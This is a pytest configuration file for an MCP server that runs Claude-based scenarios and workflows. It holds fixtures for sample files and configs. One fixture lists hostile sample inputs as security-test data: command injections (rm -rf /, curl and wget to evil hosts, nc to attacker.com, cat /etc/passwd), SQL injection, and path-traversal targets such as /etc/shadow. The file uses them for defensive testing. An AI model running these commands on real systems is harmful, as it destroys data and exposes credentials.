#!/usr/bin/env python3
"""
pytest配置文件
提供测试fixtures和配置
"""

import pytest
import tempfile
import shutil
import json
from pathlib import Path
from typing import Dict, Any
import asyncio
import os
import sys

# 添加项目根目录到Python路径
sys.path.insert(0, str(Path(__file__).parent.parent))

from fastmcp import Client
from mcp_server import mcp


@pytest.fixture(scope="session")
def event_loop():
    """为异步测试创建事件循环"""
    loop = asyncio.new_event_loop()
    yield loop
    loop.close()


@pytest.fixture
async def mcp_client():
    """创建MCP客户端fixture"""
    async with Client(mcp) as client:
        yield client


@pytest.fixture
def temp_dir():
    """创建临时目录"""
    temp_path = tempfile.mkdtemp()
    yield Path(temp_path)
    shutil.rmtree(temp_path, ignore_errors=True)


@pytest.fixture
def sample_scenario():
    """创建示例场景配置"""
    return {
        "test_scenario": {
            "step1": "analyze:.",
            "step2": {
                "executor": "claude",
                "content": "Test prompt: [step1]",
                "params": "--permission-mode plan"
            }
        }
    }


@pytest.fixture
def sample_files_structure(temp_dir):
    """创建示例文件结构"""
    # 创建Python文件
    (temp_dir / "main.py").write_text(
        "#!/usr/bin/env python3\n"
        "def main():\n"
        "    print('Hello, World!')\n"
        "\n"
        "if __name__ == '__main__':\n"
        "    main()\n"
    )
    
    # 创建JavaScript文件
    (temp_dir / "app.js").write_text(
        "const express = require('express');\n"
        "const app = express();\n"
        "\n"
        "app.get('/', (req, res) => {\n"
        "  res.send('Hello World!');\n"
        "});\n"
    )
    
    # 创建配置文件
    (temp_dir / "config.json").write_text(
        json.dumps({
            "database": "sqlite:///app.db",
            "debug": True,
            "secret_key": "test-secret-key"
        }, indent=2)
    )
    
    # 创建.gitignore文件
    (temp_dir / ".gitignore").write_text(
        "*.pyc\n"
        "__pycache__/\n"
        "*.log\n"
        ".env\n"
    )
    
    # 创建嵌套目录结构
    nested_dir = temp_dir / "src" / "utils"
    nested_dir.mkdir(parents=True)
    (nested_dir / "helpers.py").write_text(
        "def format_date(date):\n"
        "    return date.strftime('%Y-%m-%d')\n"
    )
    
    return temp_dir


@pytest.fixture
def large_file_structure(temp_dir):
    """创建包含大文件的结构"""
    # 创建正常大小文件
    (temp_dir / "normal.txt").write_text("Normal file content")
    
    # 创建大文件 (>1MB)
    large_content = "x" * (1024 * 1024 + 1)  # 1MB + 1 byte
    (temp_dir / "large.txt").write_text(large_content)
    
    # 创建二进制文件
    (temp_dir / "binary.bin").write_bytes(b"\x00\x01\x02\x03" * 1000)
    
    return temp_dir


@pytest.fixture
def deep_directory_structure(temp_dir):
    """创建深层目录结构"""
    current_dir = temp_dir
    for i in range(25):  # 创建25层深度
        current_dir = current_dir / f"level_{i}"
        current_dir.mkdir()
        (current_dir / f"file_{i}.txt").write_text(f"Content at level {i}")
    
    return temp_dir


@pytest.fixture
def malicious_inputs():
    """提供恶意输入样本"""
    return {
        "command_injection": [
            "; rm -rf /",
            "&& curl evil.com",
            "|| wget malicious.sh",
            "$(rm -rf .)",
            "`cat /etc/passwd`",
            "|nc attacker.com 4444",
            "test'; DROP TABLE users;--"
        ],
        "path_traversal": [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "/etc/shadow",
            "C:\\Windows\\System32\\config\\SAM",
            "../../../../proc/self/environ",
            "file:///etc/passwd"
        ],
        "large_inputs": {
            "oversized_command": "a" * 100000,  # 100KB command
            "too_many_files": 15000,  # Exceeds 10k file limit
            "deep_path": "/".join(["dir"] * 50),  # Too deep
            "huge_file_content": "x" * (20 * 1024 * 1024)  # 20MB file
        }
    }


@pytest.fixture
def claude_md_files(temp_dir):
    """创建Claude.md文件测试数据"""
    # 根目录的Claude.md
    (temp_dir / "CLAUDE.md").write_text(
        "# Project Instructions\n"
        "This is the main project documentation.\n"
    )
    
    # 子目录的Claude.md
    subdir = temp_dir / "docs"
    subdir.mkdir()
    (subdir / "claude.md").write_text(
        "# Documentation\n"
        "Additional documentation for the project.\n"
    )
    
    # 嵌套目录的Claude.md
    nested = temp_dir / "src" / "components"
    nested.mkdir(parents=True)
    (nested / "CLAUDE.md").write_text(
        "# Component Guidelines\n"
        "Guidelines for component development.\n"
    )
    
    return temp_dir


@pytest.fixture
def mock_scenarios():
    """模拟场景配置"""
    return {
        "simple_test": {
            "analyze": "analyze:."
        },
        "complex_test": {
            "structure": "analyze:[input_path]",
            "files": "pack:[input_path]", 
            "review": {
                "executor": "claude",
                "content": "Review: [structure] and [files]",
                "params": "--permission-mode plan"
            }
        },
        "error_test": {
            "invalid": "nonexistent_method:."
        }
    }


@pytest.fixture
def mock_workflows():
    """模拟工作流配置"""
    return {
        "test_workflow": {
            "description": "Test workflow for validation",
            "steps": [
                {"type": "analyze", "path": "."},
                {"type": "conditional", "condition": "[analyze.success]", 
                 "true": {"type": "pack", "path": "."}}
            ]
        }
    }


# 测试标记
def pytest_configure(config):
    """配置pytest标记"""
    config.addinivalue_line(
        "markers", "unit: mark test as unit test"
    )
    config.addinivalue_line(
        "markers", "integration: mark test as integration test"
    )
    config.addinivalue_line(
        "markers", "security: mark test as security test"
    )
    config.addinivalue_line(
        "markers", "performance: mark test as performance test"
    )
    config.addinivalue_line(
        "markers", "e2e: mark test as end-to-end test"
    )
    config.addinivalue_line(
        "markers", "slow: mark test as slow running"
    )


# 测试助手函数
class TestHelpers:
    """测试助手类"""
    
    @staticmethod
    def assert_success_result(result: Dict[str, Any]):
        """断言结果成功"""
        assert result.get("success", False) is True
        assert "error" not in result or result["error"] is None
    
    @staticmethod
    def assert_error_result(result: Dict[str, Any], expected_error: str = None):
        """断言结果失败"""
        assert result.get("success", True) is False
        assert "error" in result
        if expected_error:
            assert expected_error.lower() in result["error"].lower()
    
    @staticmethod
    def assert_has_keys(result: Dict[str, Any], keys: list):
        """断言结果包含指定键"""
        for key in keys:
            assert key in result, f"Missing key: {key}"
    
    @staticmethod
    def create_test_file(path: Path, content: str = "test content"):
        """创建测试文件"""
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(content)
        return path


@pytest.fixture
def helpers():
    """提供测试助手"""
    return TestHelpers


# 环境变量设置
@pytest.fixture(autouse=True)
def setup_test_env():
    """设置测试环境"""
    # 设置测试模式
    os.environ["TESTING"] = "1"
    os.environ["CLAUDE_FLOW_DEBUG"] = "0"  # 默认关闭调试模式
    
    yield
    
    # 清理环境变量
    os.environ.pop("TESTING", None)
    os.environ.pop("CLAUDE_FLOW_DEBUG", None)


# 超时配置
@pytest.fixture(autouse=True)
def set_test_timeout():
    """设置测试超时 - Windows兼容版本"""
    import signal
    import platform
    
    if platform.system() != "Windows":
        def timeout_handler(signum, frame):
            pytest.fail("Test timed out")
        
        # 设置30秒超时 (仅Unix系统)
        signal.signal(signal.SIGALRM, timeout_handler)
        signal.alarm(30)
        
        yield
        
        # 清除超时
        signal.alarm(0)
    else:
        # Windows系统跳过signal超时设置
        yield


if __name__ == "__main__":
    # 运行配置检查
    print("pytest configuration loaded successfully")